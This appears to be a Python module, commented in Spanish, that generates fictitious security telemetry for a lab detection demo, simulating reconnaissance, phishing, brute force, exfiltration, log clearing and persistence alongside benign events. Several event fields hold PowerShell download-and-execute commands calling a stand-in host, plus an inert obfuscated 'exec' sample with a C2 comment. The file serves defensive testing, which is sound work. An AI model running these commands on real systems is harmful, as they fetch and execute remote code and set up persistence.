# SPDX-License-Identifier: Apache-2.0
"""Telemetría completamente ficticia, con escenarios demostrables y ruido normal."""
from datetime import datetime, timezone, timedelta
import base64
from .model import normalize
from . import static_analysis as sa

T0 = datetime(2026, 10, 20, 16, 0, tzinfo=timezone.utc)

def generate():
    output = []
    def emit(minute, kind, source, **extras):
        e = {'timestamp': (T0 + timedelta(minutes=minute)).isoformat(),
             'kind': kind, 'source': source, 'host': 'LAB-WIN-01', 'simulated': True, **extras}
        output.append(normalize(e))
    # Fase 1: reconocimiento observable en firewall ficticio.
    for i in range(8):
        emit(i/10, 'port_probe', 'network', src_ip='198.51.100.33', dst_ip='10.10.0.15', dst_port=20+i)
    # Fase 1 (sensor pasivo de red, v0.8): escaneo ENTRANTE por flujos — un mismo
    # origen externo toca varios puertos de este equipo (R29).
    for i in range(7):
        emit(0.5 + i/8, 'inbound_connection', 'linux', src_ip='198.51.100.77',
             dst_port=20+i, details={'servicio': ''})
    # Fase 2: armamento. La red no lo observa, pero el artefacto capturado sí se
    # puede analizar estáticamente (Sesión 5). El analizador se ejecuta de verdad
    # sobre una muestra ficticia e inerte; su contenido NUNCA se ejecuta.
    emit(2, 'email_attachment', 'email', attachment='factura_urgente.js', user='analista')
    muestra = base64.b64encode(
        b"exec(__import__('base64').b64decode('cHJpbnQoJ2hvbGEnKQ=='))"
        b"  # c2: https://demo.invalid/api")
    informe = sa.analyze_artifact(muestra, name='adjunto_capturado.b64')
    output.append(sa.artifact_event(informe, host='LAB-WIN-01', source='email',
                                    timestamp=(T0 + timedelta(minutes=2, seconds=30)).isoformat(),
                                    simulated=True))
    emit(3, 'process_start', 'windows', process='powershell.exe', parent_process='WINWORD.EXE',
         user='analista', details={'encoded_command': True})
    for i in range(6):
        emit(4 + i/3, 'auth_failure', 'windows', user='analista', src_ip='192.0.2.61')
    emit(7, 'auth_success', 'windows', user='analista', src_ip='192.0.2.61')
    emit(9, 'scheduled_task_created', 'windows', user='analista', details={'task': 'ActualizacionLab'})
    for n in range(5):
        emit(10 + n/6, 'file_change', 'fim', user='analista', file_path=f'/lab/docs/informe_{n}.txt')
    emit(11, 'file_change', 'fim', file_path='/lab/conf/politica.ini', details={'integrity_changed': True})
    emit(11, 'file_change', 'fim', user='analista', file_path='/lab/docs/informe_5.txt')
    for i in range(4):
        emit(13 + i, 'net_connection', 'network', src_ip='10.10.0.15', dst_ip='203.0.113.20', dst_port=443)
    emit(20, 'outbound_transfer', 'network', dst_ip='203.0.113.55', dst_port=443, bytes_out=6_000_000)
    # Telemetría avanzada de Windows por PowerShell (v0.6):
    emit(21, 'process_start', 'windows', process='C:\\Windows\\System32\\cmd.exe', user='analista',
         details={'pid': 4321, 'cmdline': "powershell -nop -w hidden IEX(New-Object Net.WebClient).DownloadString('http://demo.invalid/a.ps1')"})
    emit(21.5, 'powershell_script', 'windows', process='powershell.exe', user='analista',
         details={'ps_event': 4104, 'texto': "IEX (New-Object Net.WebClient).DownloadString('http://demo.invalid/x'); [Reflection.Assembly]::Load($b)"})
    emit(22, 'account_change', 'windows', user='soporte_tmp',
         details={'ev': 4720, 'accion': 'usuario_creado'})
    emit(23, 'defense_status', 'windows',
         details={'desactivado': True, 'que': 'antivirus en tiempo real (Microsoft Defender)', 'antivirus': False, 'firewall': True})
    # Evasión, anti-forense y persistencia avanzada (v0.7):
    emit(24, 'log_cleared', 'windows', details={'registro': 'Security', 'ev': 1102})
    emit(24.5, 'autorun', 'windows',
         details={'nombre': 'Updater', 'comando': 'powershell -enc SQBFAFgA...', 'ubicacion': 'HKCU\\...\\Run', 'sospechoso': True})
    emit(25, 'av_exclusion', 'windows', details={'tipo': 'ruta', 'ruta': 'C:\\Users\\Public\\tmp'})
    emit(25.5, 'wmi_persistence', 'windows',
         details={'nombre': 'EvilConsumer', 'comando': "powershell -nop -c IEX(New-Object Net.WebClient).DownloadString('http://demo.invalid/w')", 'clase': 'CommandLineEventConsumer'})
    # Eventos legítimos para demostrar que no todo se etiqueta como amenaza.
    for i in range(12):
        emit(24+i, 'auth_success', 'windows', user=f'usuario{i%3}', src_ip='192.0.2.20')
    for i in range(4):
        emit(42+i*i, 'net_connection', 'network', dst_ip='198.51.100.20', dst_port=443)
    return output
